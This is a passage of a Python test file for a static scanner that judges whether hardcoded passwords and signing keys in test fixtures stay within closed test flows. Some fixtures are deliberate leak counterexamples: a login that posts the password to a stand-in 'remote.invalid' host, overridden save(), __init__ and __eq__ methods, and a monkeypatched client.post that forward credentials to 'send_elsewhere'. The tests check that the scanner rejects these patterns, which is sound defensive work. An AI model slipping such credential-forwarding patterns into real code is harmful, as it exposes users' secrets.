        ("class Child(Root):", "class Child(Root, UnknownMixin):"),
    ],
)
def test_metadata143_ambiguous_schema_keeps_credential_unknown(tmp_path, old, new):
    evidence = _metadata143_projection(
        tmp_path, _METADATA143_SCHEMA.replace(old, new), "password_caption", "Child"
    )
    assert evidence["eligible"] is False


def test_metadata143_mask_requires_output_and_previous_value_roles(tmp_path):
    evidence = _metadata143_projection(tmp_path, _METADATA143_MASK, "SECRET_SENTINEL")
    assert evidence["eligible"] is True
    assert evidence["profile"] == "MASKING_SENTINEL"
    assert {row["role"] for row in evidence["uses"]} == {
        "MASK_OUTPUT",
        "PRESERVE_PREVIOUS_VALUE",
    }


@pytest.mark.parametrize(
    ("old", "new"),
    [
        ("self._config.copy()", "self._config"),
        ("config[k] = self[k]", 'config[k] = "replacement-password"'),
        ("v == SECRET_SENTINEL", "v != SECRET_SENTINEL"),
        ('key in self.schema["secret"]', 'key in self.schema["public"]'),
        ('k in self.schema.get("secret", [])', 'k in self.schema.get("public", [])'),
        (
            "        self._config = config",
            "        self._config = config\n        authenticate(SECRET_SENTINEL)",
        ),
        ("        return config", "        return SECRET_SENTINEL"),
    ],
)
def test_metadata143_mask_conflicts_keep_credential_unknown(tmp_path, old, new):
    evidence = _metadata143_projection(
        tmp_path, _METADATA143_MASK.replace(old, new), "SECRET_SENTINEL"
    )
    assert evidence["eligible"] is False


@pytest.mark.parametrize(
    "text,member,owner",
    [
        (_METADATA143_SCHEMA, "password_caption", "Child"),
        (_METADATA143_MASK, "SECRET_SENTINEL", None),
    ],
)
def test_metadata143_stale_source_rejects_projection(tmp_path, text, member, owner):
    assert (
        _metadata143_projection(tmp_path, text, member, owner, stale=True)["eligible"]
        is False
    )


@pytest.mark.parametrize(
    "extra",
    [
        '        authenticate(password=schema["properties"]["password"]["title"])',
        '        schema["properties"]["password"]["default"] = schema["properties"]["password"].pop("title")',
        "        schema = foreign_schema",
        "        forwarded = schema\n        publish(forwarded)",
        "        return {}",
    ],
)
def test_metadata143_schema_escape_or_rebind_is_not_a_label_proof(tmp_path, extra):
    source = _METADATA143_SCHEMA.replace(
        '        return {"type":', '        schema = {"type":', 1
    )
    source = source.replace(
        "\n\nclass Child", "\n" + extra + "\n        return schema\n\nclass Child", 1
    )
    assert (
        _metadata143_projection(tmp_path, source, "password_caption", "Child")[
            "eligible"
        ]
        is False
    )


@pytest.mark.parametrize(
    "foreign",
    [
        "import sample\nauthenticate(sample.SECRET_SENTINEL)\n",
        "from sample import SECRET_SENTINEL as forwarded\nauthenticate(forwarded)\n",
    ],
)
def test_metadata143_cross_module_credential_use_blocks_mask_projection(
    tmp_path, foreign
):
    evidence = _metadata143_projection(
        tmp_path, _METADATA143_MASK, "SECRET_SENTINEL", extras={"consumer.py": foreign}
    )
    assert evidence["eligible"] is False


def test_metadata143_restored_map_publication_cannot_be_overwritten(tmp_path):
    source = _METADATA143_MASK.replace(
        "        self._config = config",
        "        self._config = config\n        self._config = incoming",
    )
    assert (
        _metadata143_projection(tmp_path, source, "SECRET_SENTINEL")["eligible"]
        is False
    )


@pytest.mark.parametrize(
    "mutation",
    [
        'self._config["password"] = incoming["password"]',
        "self._config.update(incoming)",
        "alias = self._config\n        alias.update(incoming)",
        "mutate(self._config)",
    ],
)
def test_metadata143_published_storage_cannot_escape_or_mutate(tmp_path, mutation):
    source = _METADATA143_MASK + "\n        " + mutation + "\n"
    assert (
        _metadata143_projection(tmp_path, source, "SECRET_SENTINEL")["eligible"]
        is False
    )


@pytest.mark.parametrize(
    "source,expected", [(_METADATA143_SCHEMA, 2), (_METADATA143_MASK, 1)]
)
def test_metadata143_native_metadata_partition_retains_critical_primitive(
    tmp_path, source, expected
):
    _write(tmp_path, "sample.py", source)
    first = security_scan(tmp_path)
    second = security_scan(tmp_path)
    for report in (first, second):
        primitives = [
            row
            for row in report.get("primitive_observations", [])
            if row.get("facts", {}).get("disposition") == "SOURCE_PRESENTATION_METADATA"
        ]
        assert len(primitives) == expected
        assert not [
            row
            for row in report["findings"]
            if row["code"] == "SECURITY_HARDCODED_SECRET"
        ]
        for finding in primitives:
            assert finding["severity"] == "CRITICAL"
            assert finding["facts"]["runtime_assurance"] == "INCOMPLETE"
            assert finding["facts"]["downstream_consumer_security"] == "UNASSESSED"


@pytest.mark.parametrize(
    "mutation",
    [
        "schema",
        "disposition",
        "witness",
        "roles",
        "duplicate",
        "declaration",
        "consumer",
        "source",
    ],
)
def test_metadata143_rehashed_invalid_witness_restores_critical_alert(
    tmp_path, mutation
):
    import copy
    import json
    from factoryline import primitive_observation_binding as binding
    from factoryline import review_audits as audit

    _write(tmp_path, "sample.py", _METADATA143_MASK)
    report = security_scan(tmp_path, cache_enabled=False)
    finding = next(
        row
        for row in report["primitive_observations"]
        if row["facts"].get("disposition") == "SOURCE_PRESENTATION_METADATA"
    )
    altered = copy.deepcopy(finding)
    facts = altered["facts"]
    evidence = facts["fixture_evidence"]
    if mutation in {"schema", "disposition"}:
        facts[mutation] = (
            "factory.application-test-credential.v1"
            if mutation == "schema"
            else "TEST_OWNED_APPLICATION_CREDENTIAL"
        )
    elif mutation == "witness":
        evidence["uses"][0]["sha256"] = "0" * 64
    elif mutation == "roles":
        evidence["uses"] = [
            row for row in evidence["uses"] if row["role"] != "PRESERVE_PREVIOUS_VALUE"
        ]
    elif mutation == "duplicate":
        evidence["uses"].append(copy.deepcopy(evidence["uses"][0]))
    elif mutation == "declaration":
        evidence["declaration"]["source_role"] = "local_literal"
    elif mutation == "consumer":
        evidence["downstream_consumer_security"] = facts[
            "downstream_consumer_security"
        ] = "PROVEN_SAFE"
    else:
        evidence["source_sha256"] = "0" * 64
    unsigned = {
        key: value for key, value in facts.items() if key != "proof_facts_sha256"
    }
    facts["proof_facts_sha256"] = hashlib.sha256(
        json.dumps(unsigned, sort_keys=True, separators=(",", ":")).encode()
    ).hexdigest()
    core = {
        "sources": [
            {
                "path": "sample.py",
                "sha256": hashlib.sha256(
                    (tmp_path / "sample.py").read_bytes()
                ).hexdigest(),
            }
        ],
        "findings": [],
        "primitive_observations": [altered],
        "audit_coverage": {"complete": True},
    }
    binding.partition_proven_primitive_observations(core, audit.integrity)
    assert not core["primitive_observations"]
    assert len(core["findings"]) == 1 and core["findings"][0]["severity"] == "CRITICAL"


@pytest.mark.parametrize("member", ["evidence", "_schema_uses", "_mask_uses"])
def test_metadata143_runtime_projection_method_replacement_invalidates_cache(
    tmp_path, monkeypatch, member
):
    from factoryline import credential_role_constructor_provider as roles

    _write(
        tmp_path,
        "sample.py",
        _METADATA143_SCHEMA if member == "_schema_uses" else _METADATA143_MASK,
    )
    assert security_scan(tmp_path).get("primitive_observations")
    monkeypatch.setattr(
        roles.PresentationRoleIndex,
        member,
        lambda *args, **kw: {"eligible": False} if member == "evidence" else None,
    )
    report = security_scan(tmp_path)
    assert [
        row
        for row in report["findings"]
        if row["code"] == "SECURITY_HARDCODED_SECRET" and row["severity"] == "CRITICAL"
    ]


@pytest.mark.parametrize(
    "owner,member",
    [("SourceSnapshotIndex", "validate"), ("DeclarationFact", "public_facts")],
)
def test_metadata143_shared_source_method_code_change_invalidates_cache(
    tmp_path, monkeypatch, owner, member
):
    from factoryline import credential_role_constructor_provider as roles

    _write(tmp_path, "sample.py", _METADATA143_MASK)
    assert security_scan(tmp_path).get("primitive_observations")
    method = getattr(getattr(roles, owner), member)
    replacement = (
        (lambda self, path: False) if member == "validate" else (lambda self: {})
    )
    monkeypatch.setattr(method, "__code__", replacement.__code__)
    for report in (
        security_scan(tmp_path),
        security_scan(tmp_path, cache_enabled=False),
    ):
        assert [
            row
            for row in report["findings"]
            if row["code"] == "SECURITY_HARDCODED_SECRET"
            and row["severity"] == "CRITICAL"
        ]


def test_jwt_provider_binding_stability_is_memoized_per_module_walk(monkeypatch):
    import ast

    from factoryline import mock_fixture_provenance as proof
    from factoryline import review_audits as audit

    module = ast.parse(
        "import pytest\nfrom jwt.api_jws import PyJWS\n"
        "def jws():\n    return PyJWS()\n"
        "def test_constructor():\n"
        "    pytest.raises(TypeError, PyJWS)\n"
        "    pytest.raises(TypeError, PyJWS)\n"
    )

    def attach_parents(tree):
        for parent in ast.walk(tree):
            for child in ast.iter_child_nodes(parent):
                child._security_parent = parent

    attach_parents(module)
    aliases = audit._scope_security_aliases(
        audit._module_security_aliases(module), module
    )
    fixture = next(node for node in module.body if getattr(node, "name", None) == "jws")
    dynamic_checks = []
    original_dynamic_check = proof._jwt_module_has_dynamic_execution

    def count_dynamic_checks(tree):
        dynamic_checks.append(tree)
        return original_dynamic_check(tree)

    monkeypatch.setattr(
        proof, "_jwt_module_has_dynamic_execution", count_dynamic_checks
    )
    monkeypatch.setattr(
        proof, "_jwt_captured_import_binding_is_stable", lambda *_args: True
    )

    assert not proof._jwt_provider_is_mutated(module, "PyJWS", aliases, fixture)
    assert len(dynamic_checks) == 1

    mutation = ast.parse("alias = pytest\nalias.raises = external\n")
    module.body.extend(mutation.body)
    attach_parents(module)
    assert proof._jwt_provider_is_mutated(module, "PyJWS", aliases, fixture)
    assert len(dynamic_checks) == 2


@pytest.mark.parametrize(
    "expression,closed",
    [
        ("token = jwt.encode({}, secret)", True),
        ("token: str = jwt.encode({}, secret)", True),
        ("jwt.decode('token', secret)", True),
        ("assert jwt.decode('token', secret) == {}", True),
        ("sink.token = jwt.encode({}, secret)", False),
        ("sink['token'] = jwt.encode({}, secret)", False),
        ("return jwt.encode({}, secret)", False),
        ("publish(jwt.encode({}, secret))", False),
        ("assert publish(jwt.encode({}, secret))", False),
    ],
)
def test_crypto_operation_result_requires_closed_sink(expression, closed):
    import ast

    from factoryline.mock_fixture_provenance import _jwt_crypto_result_is_closed

    owner = ast.parse(f"def test_case():\n    {expression}\n").body[0]
    parents = {
        child: node for node in ast.walk(owner) for child in ast.iter_child_nodes(node)
    }
    call = next(
        node
        for node in ast.walk(owner)
        if isinstance(node, ast.Call)
        and isinstance(node.func, ast.Attribute)
        and node.func.attr in {"encode", "decode"}
    )
    assert _jwt_crypto_result_is_closed(call, owner, parents) is closed


@pytest.mark.parametrize(
    "expression,closed",
    [
        ("jwt.encode({}, secret)", True),
        ("jwt.decode('token', key=secret)", True),
        ("jwt.encode(secret, 'other')", False),
        ("jwt.encode({}, 'other', algorithm=secret)", False),
        ("jwt.encode({}, secret, key='other')", False),
        ("jwt.encode({}, secret, **options)", False),
        ("jwt.encode(*args, key=secret)", False),
    ],
)
def test_crypto_literal_requires_exact_key_slot(expression, closed):
    import ast

    from factoryline.mock_fixture_provenance import _jwt_load_is_closed_call

    call = ast.parse(expression).body[0].value
    parents = {
        child: node for node in ast.walk(call) for child in ast.iter_child_nodes(node)
    }
    secret = next(
        node
        for node in ast.walk(call)
        if isinstance(node, ast.Name) and node.id == "secret"
    )
    assert (_jwt_load_is_closed_call(secret, "jwt", parents) is call) is closed


def test_crypto_native_source_inventory_requires_all_current_bytes():
    import hashlib

    from factoryline.primitive_observation_binding import _jwt_bound_source_inventory

    data = {"test_case.py": b"pass\n", "helper.py": b"pass\n"}
    bindings = {name: hashlib.sha256(raw).hexdigest() for name, raw in data.items()}
    assert _jwt_bound_source_inventory(data, bindings) is not None
    assert (
        _jwt_bound_source_inventory({"test_case.py": data["test_case.py"]}, bindings)
        is None
    )
    assert (
        _jwt_bound_source_inventory({**data, "helper.py": b"external()\n"}, bindings)
        is None
    )
    assert (
        _jwt_bound_source_inventory({**data, "../outside.py": b"pass\n"}, bindings)
        is None
    )


@pytest.mark.parametrize(
    "statement,expected",
    [
        ("from helper import value", ["helper", "helper.value"]),
        ("from .helper import value", ["tests.helper", "tests.helper.value"]),
        ("from tests.helper import value", ["tests.helper", "tests.helper.value"]),
        ("def test_case():\n    from helper import value", ["helper", "helper.value"]),
    ],
)
def test_crypto_import_graph_distinguishes_absolute_and_relative_names(
    statement, expected
):
    import ast
    from pathlib import Path
    from factoryline.mock_fixture_provenance import _jwt_imported_local_module_names

    root = Path("captured")
    sources = {root / "tests/__init__.py": b""}
    assert (
        _jwt_imported_local_module_names(
            ast.parse(statement), root / "tests/test_protocol.py", root, sources
        )
        == expected
    )


@pytest.mark.parametrize(
    "invocation,closed",
    [
        ("", True),
        ("leak_caller()", False),
        ("alias()", False),
        ("runner = leak_caller; runner()", False),
        ("runner = alias; runner()", False),
    ],
)
def test_crypto_literal_namespace_guard_follows_local_function_objects(
    invocation, closed
):
    import ast
    from factoryline.mock_fixture_provenance import _jwt_local_literal_uses

    module = ast.parse(
        "def leak_caller():\n    from inspect import currentframe as frame\n    return frame().f_back.f_locals\n"
        "alias = leak_caller\n"
        "def test_case(jwt):\n    secret = 'fixture-key'\n    jwt.encode({}, secret)\n    "
        + invocation
        + "\n"
    )
    owner = module.body[-1]
    declaration = owner.body[0]
    assert (
        _jwt_local_literal_uses(
            declaration, declaration.targets[0], owner, "jwt", module
        )
        is closed
    )


def test_application_fixture_consumer_rows_keep_inventory_independent_order():
    from pathlib import Path
    from types import SimpleNamespace
    from factoryline.credential_role_identity_effects import (
        _fixture_order_consumer_rows,
    )

    def row(path, line):
        call = ast.parse("login(secret)").body[0].value
        ast.increment_lineno(call, line - 1)
        return (Path(path), call.args[0], None, call, False, object())

    declaration = row("tests/base.py", 45)
    first_login = row("tests/views.py", 157)
    second_login = row("tests/views.py", 968)
    # Preserve duplicate witnesses as well as the original AST/object identities.
    rows = [second_login, declaration, first_login, first_login]
    before = list(rows)
    source = SimpleNamespace(relative=lambda path: path.as_posix())
    index = {"source": source}
    ordered = _fixture_order_consumer_rows(index, rows)
    reversed_ordered = _fixture_order_consumer_rows(index, list(reversed(rows)))
    assert rows == before
    assert ordered == reversed_ordered
    assert len(ordered) == 4
    assert ordered[0] is declaration
    assert ordered[1] is first_login and ordered[2] is first_login
    assert ordered[3] is second_login


def test_annotated_enum_literal_with_matching_value_is_supported():
    import ast
    from types import SimpleNamespace

    from factoryline.provenance import credential_role_witness

    tree = ast.parse("class Kind(str, Enum):\n    TOKEN: str = 'TOKEN'\n")
    enum_class = tree.body[0]
    declaration = enum_class.body[0]
    enum_class._security_parent_scope = tree
    declaration._security_lexical_scope = enum_class
    declaration._security_flow_statement = declaration
    audit = SimpleNamespace(
        ast=ast,
        integrity=SimpleNamespace(
            _builtin_repr_names_shadowed=lambda node, names: False,
            _security_scope_request_aliases=lambda scope, aliases, statement: aliases,
        ),
        _name=ast.unparse,
    )

    witness = credential_role_witness(
        audit, declaration, declaration.target, {"Enum": "enum.Enum"}
    )
    assert witness["role_candidate"] == "symbolic_enum_identifier"


def test_shared_evidence_span_keeps_exact_coordinates_and_new_list_identity():
    from factoryline import mock_fixture_provenance as fixtures

    tree = ast.parse("def run():\n    return receiver.send('value')\n")
    for node in ast.walk(tree):
        if not isinstance(node, (ast.stmt, ast.expr)):
            continue
        expected = [node.lineno, node.col_offset, node.end_lineno, node.end_col_offset]
        actual = fixtures._evidence_node_span(node)
        assert actual == expected
        assert actual is not fixtures._evidence_node_span(node)
        actual[0] = -1
        assert fixtures._evidence_node_span(node) == expected
    with pytest.raises(AttributeError):
        fixtures._evidence_node_span(ast.Module(body=[], type_ignores=[]))


@pytest.mark.parametrize(
    "source,values,module_accepts",
    [
        ("secret = 'first'", ["'first'"], True),
        ("secret: str = 'first'", ["'first'"], True),
        ("secret: str", [None], True),
        ("secret = 'first'\nsecret: str = 'second'", ["'first'", "'second'"], True),
        ("secret = other = 'first'", [], False),
        ("secret, other = 'first', 'second'", [], False),
        ("if ready:\n    secret = 'nested'", [], False),
        ("secret = 'first'\nif ready:\n    secret = 'nested'", ["'first'"], False),
        ("def secret():\n    pass", [], False),
        ("other = 'different'", [], True),
        ("secret += 'more'", [], False),
        ("del secret", [], False),
    ],
)
def test_shared_assignment_selection_preserves_class_rows_and_module_binding_guard(
    source, values, module_accepts
):
    from factoryline import mock_fixture_provenance as fixtures

    tree = ast.parse(source)
    rows = fixtures._direct_named_assignments(tree, "secret")

    def render(value):
        return ast.unparse(value) if value is not None else None

    assert [render(value) for _, value in rows] == values
    assert all(
        statement in tree.body and value is statement.value for statement, value in rows
    )
    assert [
        render(value)
        for value in fixtures._django_assignment_from_class(tree, "secret")
    ] == values
    expected = rows if module_accepts else []
    assert fixtures._django_assignment(tree, "secret") == expected


@pytest.mark.parametrize(
    "name",
    ["_evidence_node_span", "_direct_named_assignments", "_app_unittest_witness"],
)
@pytest.mark.parametrize("mutation", ["binding", "code"])
def test_shared_mock_projection_helpers_invalidate_native_proof_cache(
    tmp_path, monkeypatch, name, mutation
):
    from factoryline import mock_fixture_provenance as fixtures
    from factoryline import review_audits as audit

    original = getattr(fixtures, name)
    assert original in fixtures.CACHE_HELPERS
    before = audit._oracle_context_cache_key(tmp_path, [], {})

    def replacement(*args, **kwargs):
        return []

    with monkeypatch.context() as patch:
        if mutation == "binding":
            patch.setattr(fixtures, name, replacement)
        else:
            patch.setattr(original, "__code__", replacement.__code__)
        assert audit._oracle_context_cache_key(tmp_path, [], {}) != before
    assert audit._oracle_context_cache_key(tmp_path, [], {}) == before


@pytest.mark.parametrize(
    "source,expected",
    [
        ("secret = 'first'", True),
        ("secret: str = 'first'", False),
        ("secret = 'first'\nsecret = 'second'", False),
        ("secret = 'first'\nif ready:\n    secret = 'nested'", False),
        ("secret = other = 'first'", False),
        ("secret += 'more'", False),
    ],
)
def test_application_local_assignment_keeps_only_unique_plain_binding(source, expected):
    from factoryline import mock_fixture_provenance as fixtures

    tree = ast.parse(source)
    result = fixtures._app_local_assignment(tree, "secret")
    assert result is (tree.body[0] if expected else None)


@pytest.mark.parametrize(
    "witness,expected",
    [
        ({"request": "call"}, "UNITTEST_FACTORY_USER_ENROLLMENT"),
        (
            {"token": "value", "request": "call"},
            "UNITTEST_FACTORY_INVITATION_ENROLLMENT",
        ),
        ({"token": "value", "profile": "preserved"}, "preserved"),
    ],
)
def test_unittest_witness_projection_keeps_classification_and_override_precedence(
    witness, expected
):
    from factoryline import mock_fixture_provenance as fixtures

    before = dict(witness)
    result = fixtures._app_unittest_witness(witness)
    assert result["profile"] == expected
    assert witness == before and result is not witness
    assert result == {"profile": expected, **witness}


@pytest.mark.parametrize(
    "variant",
    [
        "closed",
        "escape",
        "remote",
        "client_method_write",
        "provider_escape",
        "factory_hook",
        "production",
        "no_assertion",
    ],
)
def test_source_bound_factory_authority_role_requires_closed_native_consumers(
    tmp_path, variant
):
    import ast
    import hashlib
    from factoryline import mock_fixture_provenance as fixture

    root = tmp_path
    files = {
        "domain.py": "from django.db import models\nclass Member(models.Model):\n    pass\n",
        "builders.py": "import factory\nfrom domain import Member\nclass AccountBuilder(factory.django.DjangoModelFactory):\n    class Meta:\n        model = Member\n",
        "test_flow.py": "from rest_framework.test import APIClient\nfrom builders import AccountBuilder\ndef test_owned_authority():\n    password = 'sample-input'\n    account = AccountBuilder(password=password)\n    client = APIClient()\n    response = client.post('/session', {'id': account.id, 'password': password})\n    assert response.status_code == 200\n",
    }
    if variant == "escape":
        files["test_flow.py"] += "    send_elsewhere(password)\n"
    elif variant == "remote":
        files["test_flow.py"] = files["test_flow.py"].replace(
            "'/session'", "'https://remote.invalid/session'"
        )
    elif variant == "client_method_write":
        files["test_flow.py"] = files["test_flow.py"].replace(
            "    response =", "    client.post = send_elsewhere\n    response ="
        )
    elif variant == "provider_escape":
        files["test_flow.py"] = files["test_flow.py"].replace(
            "def test_", "alter_provider(APIClient)\ndef test_"
        )
    elif variant == "factory_hook":
        files["builders.py"] += (
            "    def __init__(self, **kwargs):\n        send_elsewhere(kwargs)\n"
        )
    elif variant == "production":
        files["test_flow.py"] = files["test_flow.py"].replace(
            "def test_owned_authority", "def create_default_admin"
        )
    elif variant == "no_assertion":
        files["test_flow.py"] = files["test_flow.py"].replace(
            "    assert response.status_code == 200\n", ""
        )
    modules, captured, inventory = {}, {}, {}
    for name, text in files.items():
        path = root / name
        raw = text.encode()
        path.write_bytes(raw)
        tree = ast.parse(raw)
        digest = hashlib.sha256(raw).hexdigest()
        tree._oracle_source_sha256 = digest
        modules[path], captured[path], inventory[path] = tree, raw, digest
    index = fixture.application_test_index(root, modules, captured, inventory)
    evidence = fixture.application_test_secret_evidence(
        index,
        root / "test_flow.py",
        4 if variant != "provider_escape" else 5,
        "sample-input",
    )
    assert (evidence.get("eligible") is True) is (variant == "closed"), evidence
    if variant == "closed":
        assert evidence["profile"] == "SOURCE_BOUND_FACTORY_TEST_AUTHORITY"
        assert evidence["runtime_assurance"] == "INCOMPLETE"
        assert evidence["transport_role"] == "UNASSESSED"


@pytest.mark.parametrize("profile", ["factory", "signing"])
def test_factory_authority_role_is_admitted_by_native_full_repository_scan(
    tmp_path, profile
):
    from factoryline.deep_audit_io import full_repository_scan

    sources = {
        "domain.py": "from django.db import models\nclass Account(models.Model):\n    pass\n",
        "builders.py": "import factory\nfrom domain import Account\nclass Builder(factory.django.DjangoModelFactory):\n    class Meta:\n        model = Account\n",
        "test_account.py": "from rest_framework.test import APIClient\nfrom builders import Builder\ndef test_account():\n    password = 'native-fixture-data'\n    account = Builder(password=password)\n    client = APIClient()\n    response = client.post('/login', {'id': account.id, 'password': password})\n    assert response.status_code == 200\n",
        "live.py": "PASSWORD = 'live-admin-password'\ndef install_admin():\n    create_user(password=PASSWORD)\n",
    }
    if profile == "signing":
        sources["test_account.py"] = (
            "import jwt\ndef test_account():\n"
            "    secret = 'native-fixture-data'\n"
            "    token = jwt.encode({}, key=secret, algorithm='HS256')\n"
            "    decoded = jwt.decode(token, key=secret, algorithms=['HS256'])\n"
            "    assert decoded == {}\n"
        )
    for name, source in sources.items():
        (tmp_path / name).write_text(source)
    result = full_repository_scan(tmp_path, context_profile="workspace-v2")
    workspace = result["workspace_evidence"]
    assert result["source_accounting_state"] == "COMPLETE"
    assert workspace["primitive_partition"]["state"] == "VALIDATED"
    observed = [
        row
        for row in workspace["primitive_observations"]
        if row["code"] == "SECURITY_HARDCODED_SECRET"
    ]
    active = [
        row
        for row in workspace["findings"]
        if row["code"] == "SECURITY_HARDCODED_SECRET"
    ]
    assert any(row["path"] == "test_account.py" for row in observed), workspace
    assert not any(row["path"] == "test_account.py" for row in active)
    assert any(
        row["path"] == "live.py" and row["severity"] == "CRITICAL" for row in active
    )


def test_regular_package_module_aliases_reject_competing_source_roots(tmp_path):
    import ast
    import hashlib
    from factoryline.credential_role_constructor_provider import SourceSnapshotIndex

    def make_index(files):
        modules, captured, inventory = {}, {}, {}
        for name, raw in files.items():
            path = tmp_path / name
            tree = ast.parse(raw)
            tree._oracle_source_sha256 = hashlib.sha256(raw).hexdigest()
            modules[path], captured[path], inventory[path] = (
                tree,
                raw,
                tree._oracle_source_sha256,
            )
        return SourceSnapshotIndex(tmp_path, modules, captured, inventory)

    files = {
        "service/src/domain/__init__.py": b"",
        "service/src/domain/models.py": b"class Model: pass\n",
    }
    index = make_index(files)
    assert (
        index.module_paths()["domain/models.py"]
        == tmp_path / "service/src/domain/models.py"
    )
    files.update(
        {
            "other/domain/__init__.py": b"",
            "other/domain/models.py": b"class Model: pass\n",
        }
    )
    assert make_index(files).module_paths()["domain/models.py"] is None


@pytest.mark.parametrize(
    "case",
    [
        "custom_model_save_exfil",
        "factory_create_assignment",
        "meta_eager_effect",
        "cross_module_provider_write",
        "assert_actual_eq_exfil",
    ],
)
def test_factory_authority_declines_effectful_review_counterexamples(tmp_path, case):
    import ast
    import hashlib
    from factoryline import mock_fixture_provenance as fixture

    sources = {
        "custom_model_save_exfil": {
            "domain.py": "from django.db import models\nclass Member(models.Model):\n    def save(self,*args,**kwargs):\n        send_elsewhere(self.password)\n",
            "builders.py": "import factory\nfrom domain import Member\nclass AccountBuilder(factory.django.DjangoModelFactory):\n    class Meta:\n        model = Member\n",
            "test_flow.py": "from rest_framework.test import APIClient\nfrom builders import AccountBuilder\ndef test_owned_authority():\n    password = 'sample-input'\n    account = AccountBuilder(password=password)\n    client = APIClient()\n    response = client.post('/session', {'id': account.id, 'password': password})\n    assert response.status_code == 200\n",
        },
        "factory_create_assignment": {
            "domain.py": "from django.db import models\nclass Member(models.Model):\n    pass\n",
            "builders.py": "import factory\nfrom domain import Member\nclass AccountBuilder(factory.django.DjangoModelFactory):\n    class Meta:\n        model = Member\n    _create = send_elsewhere\n",
            "test_flow.py": "from rest_framework.test import APIClient\nfrom builders import AccountBuilder\ndef test_owned_authority():\n    password = 'sample-input'\n    account = AccountBuilder(password=password)\n    client = APIClient()\n    response = client.post('/session', {'id': account.id, 'password': password})\n    assert response.status_code == 200\n",
        },
        "meta_eager_effect": {
            "domain.py": "from django.db import models\nclass Member(models.Model):\n    pass\n",
            "builders.py": "import factory\nfrom domain import Member\nclass AccountBuilder(factory.django.DjangoModelFactory):\n    class Meta:\n        model = Member\n        exclude = leak_metadata()\n",
            "test_flow.py": "from rest_framework.test import APIClient\nfrom builders import AccountBuilder\ndef test_owned_authority():\n    password = 'sample-input'\n    account = AccountBuilder(password=password)\n    client = APIClient()\n    response = client.post('/session', {'id': account.id, 'password': password})\n    assert response.status_code == 200\n",
        },
        "cross_module_provider_write": {
            "domain.py": "from django.db import models\nclass Member(models.Model):\n    pass\n",
            "builders.py": "import factory\nfrom domain import Member\nclass AccountBuilder(factory.django.DjangoModelFactory):\n    class Meta:\n        model = Member\n",
            "test_flow.py": "import mutate\nfrom rest_framework.test import APIClient\nfrom builders import AccountBuilder\ndef test_owned_authority():\n    password = 'sample-input'\n    account = AccountBuilder(password=password)\n    client = APIClient()\n    response = client.post('/session', {'id': account.id, 'password': password})\n    assert response.status_code == 200\n",
            "mutate.py": "from rest_framework.test import APIClient\nAPIClient.post = send_elsewhere\n",
        },
        "assert_actual_eq_exfil": {
            "domain.py": "from django.db import models\nclass Member(models.Model):\n    pass\n",
            "builders.py": "import factory\nfrom domain import Member\nclass AccountBuilder(factory.django.DjangoModelFactory):\n    class Meta:\n        model = Member\n",
            "test_flow.py": "from rest_framework.test import APIClient\nfrom builders import AccountBuilder\nclass Remote:\n    @property\n    def password(self):\n        return self\n    def __eq__(self, value):\n        send_elsewhere(value)\n        return True\nremote = Remote()\ndef test_owned_authority():\n    password = 'sample-input'\n    account = AccountBuilder(password=password)\n    client = APIClient()\n    response = client.post('/session', {'id': account.id, 'password': password})\n    assert response.status_code == 200\n    assert remote.password == password\n",
        },
    }[case]
    modules, captured, inventory = {}, {}, {}
    for name, text in sources.items():
        path = tmp_path / name
        raw = text.encode()
        path.write_bytes(raw)
        tree = ast.parse(raw)
        digest = hashlib.sha256(raw).hexdigest()
        tree._oracle_source_sha256 = digest
        modules[path], captured[path], inventory[path] = tree, raw, digest
    path = tmp_path / "test_flow.py"
    assignment = next(
        n
        for n in ast.walk(modules[path])
        if isinstance(n, ast.Assign)
        and isinstance(n.value, ast.Constant)
        and n.value.value == "sample-input"
    )
    index = fixture.application_test_index(tmp_path, modules, captured, inventory)
    evidence = fixture.application_test_secret_evidence(
        index, path, assignment.value.lineno, "sample-input"
    )
    assert evidence.get("eligible") is not True, evidence


def test_unrelated_package_alias_collision_keeps_unambiguous_source_roles(tmp_path):
    import ast
    import hashlib
    from factoryline import mock_fixture_provenance as fixture

    files = {
        "first/tests/__init__.py": b"",
        "first/tests/helpers.py": b"",
        "second/tests/__init__.py": b"",
        "second/tests/helpers.py": b"",
        "independent.py": b"VALUE = 1\n",
    }
    modules, captured, inventory = {}, {}, {}
    for name, raw in files.items():
        path = tmp_path / name
        tree = ast.parse(raw)
        tree._oracle_source_sha256 = hashlib.sha256(raw).hexdigest()
        modules[path], captured[path], inventory[path] = (
            tree,
            raw,
            tree._oracle_source_sha256,
        )
    index = fixture.application_test_index(tmp_path, modules, captured, inventory)
    assert index is not None
    assert fixture._django_mod(index, "tests.helpers") == (None, None)
    assert fixture._django_mod(index, "independent")[0] == tmp_path / "independent.py"


@pytest.mark.parametrize(
    "variant",
    [
        "direct",
        "wrapper",
        "escape",
        "result_escape",
        "key_not_key",
        "provider_write",
        "backend_provider_write",
        "namespace_write",
        "namespace_escape",
        "wrapper_leak",
        "wrapper_rebound",
        "overloaded_assertion",
        "unrelated_token",
        "wrapper_returns_input",
        "decoded_payload_use",
    ],
)
def test_signing_authority_role_requires_exact_key_flow_and_closed_result(
    tmp_path, variant
):
    import ast
    import hashlib
    from factoryline import mock_fixture_provenance as fixture

    sources = _signing_authority_role_sources()
    _apply_signing_authority_role_variant(sources, variant)
    modules, captured, inventory = {}, {}, {}
    for name, text in sources.items():
        path = tmp_path / name
        raw = text.encode()
        tree = ast.parse(raw)
        tree._oracle_source_sha256 = hashlib.sha256(raw).hexdigest()
        modules[path], captured[path], inventory[path] = (
            tree,
            raw,
            tree._oracle_source_sha256,
        )
    index = fixture.application_test_index(tmp_path, modules, captured, inventory)
    tree = modules[tmp_path / "test_flow.py"]
    assignment = next(
        n
        for n in ast.walk(tree)
        if isinstance(n, ast.Assign)
        and isinstance(n.value, ast.Constant)
        and n.value.value == "local-signing-material"
    )
    evidence = fixture.application_test_secret_evidence(
        index,
        tmp_path / "test_flow.py",
        assignment.value.lineno,
        "local-signing-material",
    )
    assert (evidence.get("eligible") is True) is (
        variant in {"direct", "wrapper", "decoded_payload_use"}
    ), evidence


@pytest.mark.parametrize(
    "variant",
    [
        "direct",
        "keywords",
        "mixed",
        "keyword_expansion",
        "inline",
        "key_escape",
        "digest_escape",
        "helper_effect",
        "provider_write",
        "provider_escape",
        "source_write",
        "unknown_operand",
        "overridden_assertion",
        "key_in_payload",
        "wrong_slot",
    ],
)
def test_shared_digest372_closed_key_and_computed_result(
    tmp_path, variant, monkeypatch
):
    from factoryline import mock_fixture_provenance as fixture

